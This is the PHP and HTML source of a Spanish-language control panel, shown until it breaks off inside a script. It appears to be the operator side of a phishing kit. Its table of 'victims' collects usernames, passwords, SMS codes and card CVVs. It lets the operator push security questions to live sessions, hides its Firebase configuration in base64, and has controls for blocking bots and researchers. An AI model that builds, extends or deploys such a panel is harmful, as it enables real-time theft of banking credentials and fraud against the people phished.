<?php
// Evitar que cualquier notice/warning rompa headers o respuestas JSON
ob_start();
ini_set('display_errors', 0);

// Configuración de cookies de sesión seguras (compatible con proxy HTTPS de Render)
$is_https = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off')
    || (($_SERVER['HTTP_X_FORWARDED_PROTO'] ?? '') === 'https');

ini_set('session.cookie_httponly', 1);
ini_set('session.use_only_cookies', 1);
ini_set('session.cookie_samesite', 'Lax');
if ($is_https) {
    ini_set('session.cookie_secure', 1);
}
session_start();

// ==========================================
// CONFIGURACIÓN DE SEGURIDAD Y CREDENCIALES
// ==========================================
$CP_USER = "juancarlos";            // Cambia tu usuario aquí
$CP_PASS = "Password123..$";      // Cambia la contraseña para cortar re-autenticaciones
$SESSION_SECRET = "v1_sec_98231718293"; // CAMBIA ESTA CLAVE PARA EXPULSAR A TODOS DE GOLPE

// Configuración de Firebase
$FIREBASE_CONFIG = [
    'apiKey'            => 'QUl6YVN5Q0FIVkRzLUVfTEtvVldyMXJKdmRqSHpHTndfbU0xSjVN',
    'authDomain'        => 'ZGV2aWNlLXN0cmVhbWluZy0yZjllNjhiNi5maXJlYmFzZWFwcC5jb20=',
    'databaseURL'       => 'aHR0cHM6Ly9kZXZpY2Utc3RyZWFtaW5nLTJmOWU2OGI2LWRlZmF1bHQtcnRkYi5maXJlYmFzZWlvLmNvbQ==',
    'projectId'         => 'ZGV2aWNlLXN0cmVhbWluZy0yZjllNjhiNg==',
    'storageBucket'     => 'ZGV2aWNlLXN0cmVhbWluZy0yZjllNjhiNi5maXJlYmFzZXN0b3JhZ2UuYXBw',
    'messagingSenderId' => 'NTQyMDQ3NjIwNjYz',
    'appId'             => 'MTo1NDIwNDc2MjA2NjM6d2ViOjFlMzUyNmYxZGVlODA5MzdlZjc5YjI='
];

$CP_PATH = "";

// Directorio temporal con permisos de escritura en Render
$DATA_DIR = rtrim(sys_get_temp_dir(), '/\\') . '/cp_panel_data';
if (!is_dir($DATA_DIR)) {
    @mkdir($DATA_DIR, 0775, true);
}

// Archivos locales de seguridad en directorio escribible
$SESSIONS_FILE = $DATA_DIR . '/cp_admin_sessions.json';
$BAN_FILE      = $DATA_DIR . '/cp_banned_ips.json';
$ATTEMPTS_FILE = $DATA_DIR . '/cp_failed_attempts.json';

// Detectar IP del cliente (con soporte real para proxies y Cloudflare)
$raw_ip = $_SERVER['HTTP_CF_CONNECTING_IP'] ?? $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0';
$client_ip = trim(explode(',', $raw_ip)[0]);

function getJsonData($file) {
    if (!is_file($file)) return [];
    $content = @file_get_contents($file);
    if ($content === false) return [];
    $data = json_decode($content, true);
    return is_array($data) ? $data : [];
}

function saveJsonData($file, $data) {
    return @file_put_contents($file, json_encode($data, JSON_PRETTY_PRINT), LOCK_EX) !== false;
}

// ------------------------------------------
// CONTROL ANTI-BRUTE FORCE POR IP
// ------------------------------------------
$banned_ips = getJsonData($BAN_FILE);
if (isset($banned_ips[$client_ip])) {
    if (time() - $banned_ips[$client_ip]['banned_at'] < 3600) {
        if (ob_get_length()) ob_clean();
        http_response_code(403);
        die("<h1 style='color:red;text-align:center;margin-top:50px;font-family:sans-serif;'>[403] ACCESO BLOQUEADO POR MEDIDAS DE SEGURIDAD.</h1>");
    } else {
        unset($banned_ips[$client_ip]);
        saveJsonData($BAN_FILE, $banned_ips);
    }
}

// ------------------------------------------
// VERIFICACIÓN ESTRICTA DE INVALIDATION KEY
// ------------------------------------------
$all_admin_sessions = getJsonData($SESSIONS_FILE);

if (isset($_SESSION['cp_logged']) && $_SESSION['cp_logged'] === true) {
    if (!isset($_SESSION['cp_secret']) || $_SESSION['cp_secret'] !== $SESSION_SECRET) {
        $_SESSION = array();
        session_destroy();
        if (ob_get_length()) ob_clean();
        header("Location: cpanel.php");
        exit;
    }

    $current_token = $_SESSION['cp_token'] ?? null;
    if (!$current_token || !isset($all_admin_sessions[$current_token])) {
        $_SESSION = array();
        session_destroy();
        if (ob_get_length()) ob_clean();
        header("Location: cpanel.php");
        exit;
    } else {
        $all_admin_sessions[$current_token]['last_activity'] = time();
        saveJsonData($SESSIONS_FILE, $all_admin_sessions);
    }
}

// ------------------------------------------
// CONTROLADOR DE PETICIONES AJAX (POST)
// ------------------------------------------
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (ob_get_length()) ob_clean();
    header('Content-Type: application/json; charset=utf-8');
    $action = $_POST['action'] ?? '';

    if ($action === 'login') {
        $user = $_POST['user'] ?? '';
        $pass = $_POST['pass'] ?? '';

        if ($user === $CP_USER && $pass === $CP_PASS) {
            $attempts = getJsonData($ATTEMPTS_FILE);
            unset($attempts[$client_ip]);
            saveJsonData($ATTEMPTS_FILE, $attempts);

            if (!headers_sent()) {
                session_regenerate_id(true);
            }

            $token = bin2hex(random_bytes(32));
            $_SESSION['cp_logged'] = true;
            $_SESSION['cp_token'] = $token;
            $_SESSION['cp_secret'] = $SESSION_SECRET;

            $sessions = getJsonData($SESSIONS_FILE);
            $sessions[$token] = [
                'user' => $user,
                'ip' => $client_ip,
                'ua' => $_SERVER['HTTP_USER_AGENT'] ?? 'Desconocido',
                'login_time' => time(),
                'last_activity' => time()
            ];
            saveJsonData($SESSIONS_FILE, $sessions);

            echo json_encode(['success' => true]);
        } else {
            $attempts = getJsonData($ATTEMPTS_FILE);
            $count = ($attempts[$client_ip]['count'] ?? 0) + 1;
            $attempts[$client_ip] = ['count' => $count, 'last_time' => time()];
            saveJsonData($ATTEMPTS_FILE, $attempts);

            if ($count >= 3) {
                $banned_ips[$client_ip] = ['banned_at' => time(), 'reason' => '3 intentos fallidos'];
                saveJsonData($BAN_FILE, $banned_ips);
            }

            echo json_encode(['success' => false, 'message' => "Credenciales incorrectas. Intentos restantes: " . max(0, 3 - $count)]);
        }
        exit;
    }

    if ($action === 'logout') {
        if (isset($_SESSION['cp_token'])) {
            $sessions = getJsonData($SESSIONS_FILE);
            unset($sessions[$_SESSION['cp_token']]);
            saveJsonData($SESSIONS_FILE, $sessions);
        }
        $_SESSION = array();
        session_destroy();
        echo json_encode(['success' => true]);
        exit;
    }

    if ($action === 'get_admin_sessions') {
        if (!isset($_SESSION['cp_logged']) || $_SESSION['cp_logged'] !== true) {
            echo json_encode(['success' => false, 'message' => 'No autorizado']);
            exit;
        }
        $sessions = getJsonData($SESSIONS_FILE);
        echo json_encode([
            'success' => true,
            'current_token' => $_SESSION['cp_token'] ?? '',
            'sessions' => array_values(array_map(function($k, $v) {
                $v['token'] = $k;
                return $v;
            }, array_keys($sessions), $sessions))
        ]);
        exit;
    }

    if ($action === 'revoke_admin_session') {
        if (!isset($_SESSION['cp_logged']) || $_SESSION['cp_logged'] !== true) {
            echo json_encode(['success' => false, 'message' => 'No autorizado']);
            exit;
        }
        $target_token = $_POST['token'] ?? '';
        $sessions = getJsonData($SESSIONS_FILE);
        if (isset($sessions[$target_token])) {
            unset($sessions[$target_token]);
            saveJsonData($SESSIONS_FILE, $sessions);
            echo json_encode(['success' => true]);
        } else {
            echo json_encode(['success' => false, 'message' => 'Sesión no encontrada']);
        }
        exit;
    }

    if ($action === 'purge_all_sessions') {
        if (!isset($_SESSION['cp_logged']) || $_SESSION['cp_logged'] !== true) {
            echo json_encode(['success' => false, 'message' => 'No autorizado']);
            exit;
        }
        saveJsonData($SESSIONS_FILE, []);
        $_SESSION = array();
        session_destroy();

        echo json_encode(['success' => true]);
        exit;
    }
}

$is_logged = isset($_SESSION['cp_logged']) && $_SESSION['cp_logged'] === true;
if (ob_get_length()) ob_end_flush();
?>
<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Panel de Control</title>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700;800;900&display=swap" rel="stylesheet"/>
<link href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.0/css/all.min.css" rel="stylesheet"/>
<style>
:root{
  --bg:#080707;--s1:#110e0e;--s2:#1a1413;--s3:#251c19;
  --border:#3a2a24;--border2:#503a31;
  --text:#ffffff;--muted:#9ca3af;--muted2:#cbd5e1;
  --accent:#dc2626;--accent2:#991b1b;
  --gold:#f59e0b;--yellow:#fbbf24;
  --brown:#4a2b1f;--brown-dark:#24140e;
  --green:#10b981;--red:#ef4444;--orange:#f97316;
  --purple:#8b5cf6;--teal:#06b6d4;--pink:#ec4899;
}
*{margin:0;padding:0;box-sizing:border-box;}
body{font-family:'Inter',sans-serif;background:var(--bg);color:var(--text);font-size:12px;min-height:100vh;overflow-x:hidden;}

#particles{position:fixed;inset:0;pointer-events:none;z-index:0;overflow:hidden;}
.particle{position:absolute;width:2px;height:2px;background:rgba(220,38,38,.45);border-radius:50%;animation:float linear infinite;box-shadow:0 0 4px rgba(251,191,36,.6);}
@keyframes float{0%{transform:translateY(100vh) scale(0);opacity:0}10%{opacity:1}90%{opacity:.3}100%{transform:translateY(-10px) scale(1);opacity:0}}

#login-screen{
  position:fixed;inset:0;
  background:radial-gradient(ellipse at 50% 0%,#2e0c0c 0%,#1a0d09 45%,#080707 80%);
  display:<?php echo $is_logged ? 'none' : 'flex'; ?>;align-items:center;justify-content:center;z-index:1000;
}
.login-card{
  background:linear-gradient(145deg,rgba(17,14,14,.97),rgba(26,20,19,.94));
  border:1px solid rgba(220,38,38,.35);border-radius:24px;
  padding:44px 40px;width:100%;max-width:410px;
  box-shadow:0 32px 100px rgba(0,0,0,.9),0 0 50px rgba(220,38,38,.15),inset 0 1px 0 rgba(251,191,36,.1);
  animation:loginIn .5s cubic-bezier(.34,1.56,.64,1);position:relative;overflow:hidden;
}
.login-card::before{
  content:'';position:absolute;top:-1px;left:15%;right:15%;height:2px;
  background:linear-gradient(90deg,transparent,#dc2626,#fbbf24,#dc2626,transparent);
}
@keyframes loginIn{from{opacity:0;transform:translateY(30px) scale(.97)}to{opacity:1;transform:translateY(0) scale(1)}}
.login-badge{display:flex;align-items:center;justify-content:center;gap:10px;margin-bottom:12px;}
.login-title{text-align:center;font-size:20px;font-weight:900;color:#fff;margin-bottom:4px;letter-spacing:-.3px;}
.login-sub{text-align:center;font-size:11px;color:var(--muted);margin-bottom:26px;}
.lf{margin-bottom:16px;}
.lf label{display:block;font-size:10px;font-weight:700;color:var(--muted2);text-transform:uppercase;letter-spacing:.8px;margin-bottom:7px;}
.lf input{
  width:100%;background:rgba(255,255,255,.05);border:1px solid var(--border2);
  border-radius:12px;padding:13px 16px;color:var(--text);font-size:14px;font-family:inherit;
  outline:none;transition:all .2s;
}
.lf input:focus{border-color:var(--accent);background:rgba(220,38,38,.06);box-shadow:0 0 0 3px rgba(220,38,38,.2);}
.login-err{color:var(--red);font-size:11px;margin-bottom:12px;display:none;text-align:center;padding:8px;background:rgba(239,68,68,.08);border-radius:8px;border:1px solid rgba(239,68,68,.2);}
.btn-login{
  width:100%;padding:14px;margin-top:6px;
  background:linear-gradient(135deg,var(--accent),#801414);color:#ffffff;border:1px solid rgba(251,191,36,.3);
  border-radius:12px;font-size:14px;font-weight:800;cursor:pointer;font-family:inherit;
  transition:all .2s;box-shadow:0 4px 22px rgba(220,38,38,.45);letter-spacing:.3px;text-transform:uppercase;
}
.btn-login:hover{transform:translateY(-1px);box-shadow:0 6px 30px rgba(220,38,38,.65);border-color:var(--yellow);}
.btn-login:active{transform:translateY(0);}

#topbar{
  display:flex;align-items:center;gap:10px;
  background:rgba(14,11,11,.94);backdrop-filter:blur(20px);
  border-bottom:1px solid rgba(220,38,38,.25);padding:10px 20px;
  position:sticky;top:0;z-index:100;flex-wrap:wrap;
  box-shadow:0 4px 20px rgba(0,0,0,.6);
}
.topbar-logo{display:flex;align-items:center;gap:10px;}
.logo-name{font-size:15px;font-weight:900;background:linear-gradient(135deg,#ffffff 20%,#fbbf24 65%,#ef4444 100%);-webkit-background-clip:text;-webkit-text-fill-color:transparent;letter-spacing:.3px;}
.logo-sub{font-size:9px;color:var(--muted);letter-spacing:.5px;text-transform:uppercase;}
.topbar-right{margin-left:auto;display:flex;align-items:center;gap:8px;}
#btn-logout{
  background:rgba(239,68,68,.12);border:1px solid rgba(239,68,68,.25);
  color:var(--red);border-radius:8px;padding:6px 14px;
  font-size:11px;font-weight:700;cursor:pointer;font-family:inherit;transition:all .2s;
}
#btn-logout:hover{background:rgba(239,68,68,.25);border-color:rgba(239,68,68,.4);}
.btn-admin-sess{
  background:rgba(245,158,11,.12);border:1px solid rgba(245,158,11,.3);
  color:#fbbf24;border-radius:8px;padding:6px 12px;
  font-size:11px;font-weight:700;cursor:pointer;font-family:inherit;transition:all .2s;
}
.btn-admin-sess:hover{background:rgba(245,158,11,.22);}
.btn-sound{
  background:rgba(16,185,129,.12);border:1px solid rgba(16,185,129,.3);
  color:#34d399;border-radius:8px;padding:6px 12px;
  font-size:11px;font-weight:700;cursor:pointer;font-family:inherit;transition:all .2s;
}
.btn-sound.muted{
  background:rgba(100,116,139,.15);border-color:rgba(100,116,139,.3);
  color:var(--muted);
}

.live-dot{width:6px;height:6px;border-radius:50%;background:var(--green);box-shadow:0 0 6px var(--green);animation:pulse-dot 2s infinite;}
@keyframes pulse-dot{0%,100%{opacity:1;box-shadow:0 0 6px var(--green)}50%{opacity:.5;box-shadow:0 0 14px var(--green)}}

.counters{display:flex;gap:10px;padding:16px 20px 0;flex-wrap:wrap;}
.counter-card{
  background:linear-gradient(145deg,var(--s1),var(--s2));
  border:1px solid var(--border);border-radius:14px;padding:14px 18px;
  display:flex;align-items:center;gap:12px;min-width:110px;
  transition:transform .2s,box-shadow .2s;cursor:default;
  animation:slideIn .4s ease both;
}
.counter-card:hover{transform:translateY(-2px);box-shadow:0 8px 24px rgba(0,0,0,.3);}
.counter-icon{width:36px;height:36px;border-radius:10px;display:flex;align-items:center;justify-content:center;font-size:16px;}
.counter-card .num{font-size:24px;font-weight:800;line-height:1;}
.counter-card .lbl{font-size:10px;color:var(--muted);margin-top:2px;font-weight:500;}
@keyframes slideIn{from{opacity:0;transform:translateY(12px)}to{opacity:1;transform:translateY(0)}}

.toolbar{display:flex;align-items:center;gap:10px;padding:14px 20px 0;flex-wrap:wrap;}
.search-box{
  display:flex;align-items:center;gap:8px;background:var(--s1);
  border:1px solid var(--border2);border-radius:9px;padding:6px 12px;
}
.search-box i{color:var(--muted);font-size:11px;}
.search-box input{
  background:transparent;border:none;color:var(--text);font-size:11px;
  font-family:inherit;outline:none;width:210px;
}

.wrap{padding:16px 20px;overflow-x:auto;}
table{width:100%;border-collapse:separate;border-spacing:0 4px;min-width:900px;}
thead th{
  padding:10px 10px;text-align:center;font-size:9px;font-weight:700;
  color:var(--muted);text-transform:uppercase;letter-spacing:.8px;
  background:transparent;white-space:nowrap;
}
tbody tr{
  background:var(--s1);border-radius:10px;
  transition:all .2s;animation:rowIn .3s ease both;
}
@keyframes rowIn{from{opacity:0;transform:translateX(-8px)}to{opacity:1;transform:translateX(0)}}
tbody tr:hover{background:var(--s2);transform:translateX(2px);}
tbody td{
  padding:10px 10px;text-align:center;vertical-align:middle;
  border-top:1px solid rgba(30,45,71,.5);border-bottom:1px solid rgba(30,45,71,.5);
  font-size:11px;
}
tbody td:first-child{border-left:1px solid rgba(30,45,71,.5);border-radius:10px 0 0 10px;padding-left:14px;text-align:left;}
tbody td:last-child{border-right:1px solid rgba(30,45,71,.5);border-radius:0 10px 10px 0;padding-right:10px;}

.cell-id{font-size:9px;color:var(--muted);max-width:100px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;}
.cell-data{font-weight:600;}
.cell-data.empty{color:var(--border2);font-style:italic;font-weight:400;}

.s-online{display:inline-flex;align-items:center;gap:5px;background:rgba(16,185,129,.1);border:1px solid rgba(16,185,129,.2);color:var(--green);border-radius:20px;padding:3px 10px;font-size:9px;font-weight:700;letter-spacing:.5px;}
.s-offline{display:inline-flex;align-items:center;gap:5px;background:rgba(100,116,139,.08);border:1px solid rgba(100,116,139,.15);color:var(--muted);border-radius:20px;padding:3px 10px;font-size:9px;font-weight:700;letter-spacing:.5px;}
.s-dot{width:5px;height:5px;border-radius:50%;}
.s-dot-on{background:var(--green);box-shadow:0 0 6px var(--green);animation:pulse-dot 2s infinite;}
.s-dot-off{background:var(--muted);}

.btn-group{display:flex;flex-wrap:wrap;gap:4px;justify-content:center;}
.btn{
  display:inline-flex;align-items:center;gap:4px;
  border:none;border-radius:7px;padding:5px 9px;
  font-size:10px;font-weight:600;cursor:pointer;font-family:inherit;
  transition:all .15s;white-space:nowrap;letter-spacing:.1px;
}
.btn-sm{padding:6px 11px;}
.btn:hover{transform:translateY(-1px);filter:brightness(1.15);}
.btn:active{transform:translateY(0);filter:brightness(.95);}
.btn-red{background:rgba(239,68,68,.15);color:#f87171;border:1px solid rgba(239,68,68,.2);}
.btn-teal{background:rgba(6,182,212,.15);color:#22d3ee;border:1px solid rgba(6,182,212,.2);}
.btn-orange{background:rgba(245,158,11,.15);color:#fbbf24;border:1px solid rgba(245,158,11,.2);}
.btn-purple{background:rgba(139,92,246,.15);color:#a78bfa;border:1px solid rgba(139,92,246,.2);}
.btn-blue{background:rgba(26,111,212,.2);color:#60a5fa;border:1px solid rgba(26,111,212,.25);}
.btn-danger{background:rgba(239,68,68,.2);color:#fca5a5;border:1px solid rgba(239,68,68,.3);}
.btn-muted{background:rgba(100,116,139,.1);color:var(--muted2);border:1px solid rgba(100,116,139,.15);}

.bot-warn{display:inline-flex;align-items:center;gap:4px;background:rgba(245,158,11,.15);border:1px solid rgba(245,158,11,.3);color:var(--orange);border-radius:6px;padding:2px 7px;font-size:9px;font-weight:700;cursor:pointer;animation:warnPulse 2s infinite;}
@keyframes warnPulse{0%,100%{box-shadow:0 0 0 0 rgba(245,158,11,.4)}50%{box-shadow:0 0 0 4px rgba(245,158,11,0)}}

.modal-overlay{
  position:fixed;inset:0;background:rgba(0,0,0,.75);backdrop-filter:blur(6px);
  z-index:500;display:none;align-items:center;justify-content:center;
}
.modal-overlay.active{display:flex;animation:fadeOverlay .2s ease;}
@keyframes fadeOverlay{from{opacity:0}to{opacity:1}}
.modal-box{
  background:linear-gradient(145deg,var(--s1),var(--s2));
  border:1px solid var(--border2);border-radius:20px;padding:28px 30px;
  width:100%;max-width:460px;position:relative;
  box-shadow:0 24px 80px rgba(0,0,0,.6);
  animation:modalIn .25s cubic-bezier(.34,1.56,.64,1);
}
@keyframes modalIn{from{opacity:0;transform:scale(.94) translateY(10px)}to{opacity:1;transform:scale(1) translateY(0)}}
.modal-title{font-size:15px;font-weight:700;margin-bottom:4px;display:flex;align-items:center;gap:8px;}
.modal-sub{font-size:11px;color:var(--muted);margin-bottom:20px;}
.modal-close{position:absolute;top:16px;right:16px;background:rgba(255,255,255,.06);border:1px solid var(--border);color:var(--muted);border-radius:8px;width:28px;height:28px;display:flex;align-items:center;justify-content:center;cursor:pointer;font-size:12px;transition:all .2s;}
.modal-close:hover{background:rgba(239,68,68,.15);color:var(--red);border-color:rgba(239,68,68,.2);}
.mf{margin-bottom:14px;}
.mf label{display:block;font-size:10px;font-weight:600;color:var(--muted);letter-spacing:.5px;text-transform:uppercase;margin-bottom:6px;}
.mf input,.mf textarea{
  width:100%;background:rgba(255,255,255,.04);border:1px solid var(--border2);
  border-radius:10px;padding:11px 14px;color:var(--text);font-size:12px;font-family:inherit;
  outline:none;transition:all .2s;resize:none;
}
.mf input:focus,.mf textarea:focus{border-color:var(--accent);box-shadow:0 0 0 3px rgba(26,111,212,.12);}
.modal-actions{display:flex;gap:8px;margin-top:20px;}
.modal-actions .btn{flex:1;justify-content:center;padding:10px;}

.block-pop{
  position:fixed;background:linear-gradient(145deg,#0f1928,#161f30);
  border:1px solid rgba(245,158,11,.25);border-radius:14px;padding:14px;
  z-index:600;min-width:200px;box-shadow:0 16px 50px rgba(0,0,0,.7);
  animation:popIn .2s cubic-bezier(.34,1.56,.64,1);display:none;
}
.block-pop.active{display:block;}
@keyframes popIn{from{opacity:0;transform:scale(.9)}to{opacity:1;transform:scale(1)}}
.block-pop-title{font-size:10px;font-weight:700;color:var(--orange);margin-bottom:10px;display:flex;align-items:center;gap:5px;letter-spacing:.5px;text-transform:uppercase;}
.block-opt{
  display:flex;align-items:center;gap:8px;padding:8px 10px;
  border-radius:8px;cursor:pointer;transition:background .15s;margin-bottom:4px;
  font-size:11px;font-weight:500;
}
.block-opt:hover{background:rgba(255,255,255,.06);}
.block-opt:last-child{margin-bottom:0;}
.block-opt i{width:14px;text-align:center;}

#empty-state{
  display:none;flex-direction:column;align-items:center;justify-content:center;
  padding:60px 20px;color:var(--muted);gap:12px;
}
#empty-state i{font-size:40px;opacity:.2;}
#empty-state p{font-size:13px;opacity:.5;}

#toast{
  position:fixed;bottom:24px;right:24px;
  background:rgba(11,17,32,.95);border:1px solid var(--border2);
  border-radius:12px;padding:12px 18px;font-size:12px;font-weight:600;
  box-shadow:0 8px 30px rgba(0,0,0,.5);z-index:900;
  opacity:0;transform:translateY(10px);transition:all .3s;pointer-events:none;
  backdrop-filter:blur(10px);
}
#toast.show{opacity:1;transform:translateY(0);}

.admin-sess-item {
  display: flex; align-items: center; justify-content: space-between;
  padding: 10px 12px; background: rgba(255,255,255,.03); border: 1px solid var(--border2);
  border-radius: 10px; margin-bottom: 8px; font-size: 11px;
}
.admin-sess-item:last-child { margin-bottom: 0; }
.admin-sess-info { display: flex; flex-direction: column; gap: 2px; }
.admin-sess-badge {
  font-size: 9px; padding: 2px 6px; border-radius: 4px; font-weight: 700; display: inline-block; width: fit-content;
}
</style>
</head>
<body>

<div id="particles"></div>
<div id="toast"></div>

<div class="block-pop" id="block-pop">
  <div class="block-pop-title"><i class="fas fa-shield-alt"></i> BLOQUEAR</div>
  <div class="block-opt" id="bopt-ip" onclick="blockAction('ip')">
    <i class="fas fa-network-wired" style="color:var(--orange)"></i>
    <span>Bloquear IP</span>
  </div>
  <div class="block-opt" id="bopt-up" onclick="blockAction('userpass')">
    <i class="fas fa-user-slash" style="color:var(--red)"></i>
    <span>Bloquear User+Pass</span>
  </div>
  <div class="block-opt" id="bopt-all" onclick="blockAction('all')" style="color:var(--red)">
    <i class="fas fa-skull" style="color:var(--red)"></i>
    <span style="color:var(--red);font-weight:700">Todo + borrar sesiones</span>
  </div>
  <div class="block-opt" id="bopt-bot" onclick="blockAction('bot')" style="color:#8b5cf6; background:rgba(139,92,246,0.1)">
    <i class="fas fa-robot" style="color:#8b5cf6"></i>
    <span style="color:#8b5cf6;font-weight:700">Erradicar Bot (Avanzado)</span>
  </div>
</div>

<div class="modal-overlay" id="modal-preguntas">
  <div class="modal-box">
    <button class="modal-close" onclick="closeModal('modal-preguntas')"><i class="fas fa-times"></i></button>
    <div class="modal-title"><i class="fas fa-question-circle" style="color:var(--purple)"></i> Preguntas de Seguridad</div>
    <div class="modal-sub" id="mpreg-sub">Escribe las 2 preguntas que verá la sesión</div>
    <div class="mf">
      <label><i class="fas fa-1" style="font-size:9px"></i> Pregunta 1</label>
      <input type="text" id="mpreg-q1" placeholder="Ej: ¿Cuál es el nombre de tu mascota?" />
    </div>
    <div class="mf">
      <label><i class="fas fa-2" style="font-size:9px"></i> Pregunta 2</label>
      <input type="text" id="mpreg-q2" placeholder="Ej: ¿Cuál es tu ciudad de nacimiento?" />
    </div>
    <div class="modal-actions">
      <button class="btn btn-muted" onclick="closeModal('modal-preguntas')">Cancelar</button>
      <button class="btn btn-purple" onclick="sendPreguntas()"><i class="fas fa-paper-plane"></i> Enviar Preguntas</button>
    </div>
  </div>
</div>

<div class="modal-overlay" id="modal-admin-sessions">
  <div class="modal-box" style="max-width:550px;">
    <button class="modal-close" onclick="closeModal('modal-admin-sessions')"><i class="fas fa-times"></i></button>
    <div class="modal-title"><i class="fas fa-user-shield" style="color:var(--purple)"></i> Sesiones de Control Panel Abiertas</div>
    <div class="modal-sub">Supervisa y cierra el acceso a otros navegadores o personas logueadas.</div>
    <div id="admin-sessions-list" style="max-height: 300px; overflow-y: auto; margin-bottom: 12px;"></div>
    <div class="modal-actions">
      <button class="btn btn-danger" onclick="purgeAllAdminSessions()"><i class="fas fa-skull"></i> CERRAR TODAS LAS SESIONES</button>
      <button class="btn btn-purple" onclick="fetchAdminSessions()"><i class="fas fa-sync-alt"></i> Actualizar Listado</button>
    </div>
  </div>
</div>

<div id="login-screen">
  <div class="login-card">
    <div class="login-badge">
      <div style="width:52px;height:52px;border-radius:14px;background:linear-gradient(135deg,#dc2626,#381d14);border:1px solid rgba(251,191,36,.5);display:flex;align-items:center;justify-content:center;box-shadow:0 0 24px rgba(220,38,38,.45);">
        <i class="fas fa-shield-alt" style="color:#fbbf24;font-size:24px;"></i>
      </div>
    </div>
    <div class="login-title" style="font-size:22px;font-weight:900;letter-spacing:.5px;background:linear-gradient(135deg,#ffffff 25%,#fbbf24 65%,#ef4444 100%);-webkit-background-clip:text;-webkit-text-fill-color:transparent;">PANEL DE CONTROL</div>
    <div class="login-sub">Acceso restringido</div>
    <div class="lf"><label>Usuario</label><input type="text" id="inp-user" placeholder="Usuario" autocomplete="off"/></div>
    <div class="lf"><label>Contraseña</label><input type="password" id="inp-pass" placeholder="••••••••" autocomplete="off"/></div>
    <div class="login-err" id="login-err"><i class="fas fa-exclamation-triangle"></i> Credenciales incorrectas</div>
    <button class="btn-login" id="btn-login-cp"><i class="fas fa-sign-in-alt"></i> Ingresar al Panel</button>
  </div>
</div>

<div id="panel" style="display:<?php echo $is_logged ? 'block' : 'none'; ?>;position:relative;z-index:1;">
  <div id="topbar">
    <div class="topbar-logo">
      <div style="width:34px;height:34px;border-radius:8px;background:linear-gradient(135deg,#dc2626,#381d14);border:1px solid rgba(251,191,36,.45);display:flex;align-items:center;justify-content:center;box-shadow:0 0 12px rgba(220,38,38,.4);">
        <i class="fas fa-shield-alt" style="color:#fbbf24;font-size:16px;"></i>
      </div>
      <div>
        <div class="logo-name">PANEL DE CONTROL</div>
        <div class="logo-sub">LIVE CONTROL</div>
      </div>
    </div>
    <div style="display:flex;align-items:center;gap:6px;margin-left:10px;">
      <div class="live-dot"></div>
      <span style="font-size:10px;color:var(--green);font-weight:700;">FIREBASE ACTIVO</span>
    </div>
    <div class="topbar-right">
      <button class="btn-sound" id="btn-sound" onclick="toggleSound()" title="Probar o silenciar alertas de audio"><i class="fas fa-volume-up"></i> Sonido ON</button>
      <button class="btn-admin-sess" onclick="openAdminSessionsModal()"><i class="fas fa-user-shield"></i> Admins CP: <b id="cp-admin-cnt">1</b></button>
      <span class="vcnt-lbl">Sesiones: <b id="vcnt">0</b></span>
      <button id="btn-logout"><i class="fas fa-power-off"></i> Salir</button>
    </div>
  </div>

  <div class="counters">
    <div class="counter-card" style="animation-delay:.0s">
      <div class="counter-icon" style="background:rgba(220,38,38,.18)"><i class="fas fa-users" style="color:var(--accent)"></i></div>
      <div><div class="num" id="s-total">0</div><div class="lbl">Total</div></div>
    </div>
    <div class="counter-card" style="animation-delay:.05s">
      <div class="counter-icon" style="background:rgba(16,185,129,.15)"><i class="fas fa-circle" style="color:var(--green);font-size:10px"></i></div>
      <div><div class="num" id="s-online" style="color:var(--green)">0</div><div class="lbl">En línea</div></div>
    </div>
    <div class="counter-card" style="animation-delay:.1s">
      <div class="counter-icon" style="background:rgba(245,158,11,.15)"><i class="fas fa-key" style="color:var(--orange)"></i></div>
      <div><div class="num" id="s-creds" style="color:var(--orange)">0</div><div class="lbl">Con clave</div></div>
    </div>
    <div class="counter-card" style="animation-delay:.15s">
      <div class="counter-icon" style="background:rgba(6,182,212,.15)"><i class="fas fa-sms" style="color:var(--teal)"></i></div>
      <div><div class="num" id="s-sms" style="color:var(--teal)">0</div><div class="lbl">Con SMS</div></div>
    </div>
    <div class="counter-card" style="animation-delay:.2s">
      <div class="counter-icon" style="background:rgba(139,92,246,.15)"><i class="fas fa-question" style="color:var(--purple)"></i></div>
      <div><div class="num" id="s-pregs" style="color:var(--purple)">0</div><div class="lbl">Preguntas</div></div>
    </div>
    <div class="counter-card" style="animation-delay:.25s">
      <div class="counter-icon" style="background:rgba(239,68,68,.12)"><i class="fas fa-robot" style="color:var(--red)"></i></div>
      <div><div class="num" id="s-bots" style="color:var(--red)">0</div><div class="lbl">Sospechosos</div></div>
    </div>
  </div>

  <div class="toolbar">
    <div class="search-box">
      <i class="fas fa-search"></i>
      <input type="text" id="search-input" placeholder="Buscar usuario, clave, SMS..." oninput="filterTable(this.value)"/>
    </div>
    <button class="btn btn-danger btn-sm" onclick="clearAll()"><i class="fas fa-trash"></i> Limpiar todo</button>
    <button class="btn btn-sm" style="background:rgba(245,158,11,.15);color:#fbbf24;border:1px solid rgba(245,158,11,.3)" onclick="purgeBots()"><i class="fas fa-robot"></i> Borrar Bots</button>
  </div>

  <div class="wrap">
    <div id="empty-state">
      <i class="fas fa-satellite-dish"></i>
      <p>Esperando conexiones...</p>
    </div>
    <div id="table-wrap" style="display:none;">
      <table>
        <thead>
          <tr>
            <th style="text-align:left">ID SESIÓN</th>
            <th>USUARIO</th>
            <th>CLAVE</th>
            <th>SMS / CVV</th>
            <th>PREGUNTAS</th>
            <th>PÁGINA</th>
            <th>ESTADO</th>
            <th>ACCIONES</th>
            <th>CONTROL</th>
          </tr>
        </thead>
        <tbody id="victims-body"></tbody>
      </table>
    </div>
  </div>
</div>

<script src="https://www.gstatic.com/firebasejs/9.22.1/firebase-app-compat.js"></script>
<script src="https://www.gstatic.com/firebasejs/9.22.1/firebase-database-compat.js"></script>

<script>
(function(){
  const c = document.getElementById('particles');
  for(let i=0;i<25;i++){
    const p=document.createElement('div');
    p.className='particle';
